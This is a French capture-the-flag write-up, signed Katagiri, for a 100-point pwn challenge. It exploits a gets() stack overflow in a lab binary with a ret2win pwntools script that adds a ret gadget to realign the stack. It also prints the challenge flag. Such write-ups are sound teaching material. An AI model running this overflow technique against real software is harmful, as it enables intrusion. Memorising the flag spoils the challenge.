# La mine de Simandou

- Catégorie : pwn
- Points : 100

## L'énoncé

Binaire ELF x86_64 non-strippé `simandou` servi via `nc <ip> <port>` : buffer overflow pour atteindre `win()`.

## Ce que j'ai fait

1. `checksec` : no canary, NX désactivé, no PIE. `vuln()` utilise `gets()` sur un buffer de 64 octets → offset 72 (64 + saved RBP). `win_lore` est un leurre, `win` (0x401261) exécute `system("/bin/cat /flag.txt")`.
2. `b'A'*72 + p64(win)` atteint `win()` mais `system()` reste muet : pile désalignée de 8 octets.
3. Insérer le gadget `ret` 0x401316 avant `win` pour réaligner ; le flag s'affiche.

## Ce que j'ai tapé

```bash
checksec --file=./simandou
Arch:     amd64-64-little
Stack:    No canary found
NX:       NX disabled
PIE:      No PIE (0x400000)

objdump -d simandou | grep -E "win|vuln"
000000000040123b <win_lore>:
0000000000401261 <win>:
```

`vuln` appelle `gets()` sur `rbp-0x40`. Mon premier essai sautait bien dans `win()`, mais `system()` ne sortait rien ; avec le gadget `ret` en `0x401316` avant `win` (`0x401261`), le flag s'affiche.

## Le script

```python
from pwn import *
context.arch = 'amd64'

io = remote('<ip>', <port>)

ret_gadget = 0x401316  # simple 'ret'
win = 0x401261         # system("/bin/cat /flag.txt")

io.recvuntil(b':')
io.send(b'A'*72 + p64(ret_gadget) + p64(win) + b'\n')
print(io.recvall(timeout=5).decode(errors='replace'))
```

## Fausses pistes

Saut direct vers `win` : le message s'affiche mais `system()` ne sort rien à cause du désalignement de la pile (movaps/SSE).

## Ce que j'en retiens

Sur un `system()` x86-64, si la fonction cible s'exécute sans sortie, suspecter un désalignement de 8 octets et insérer un gadget `ret` avant l'adresse cible.


## Flag

```
GN{dcfd20664b7fcaed2b4756fd54d1f816}
```

---

Katagiri
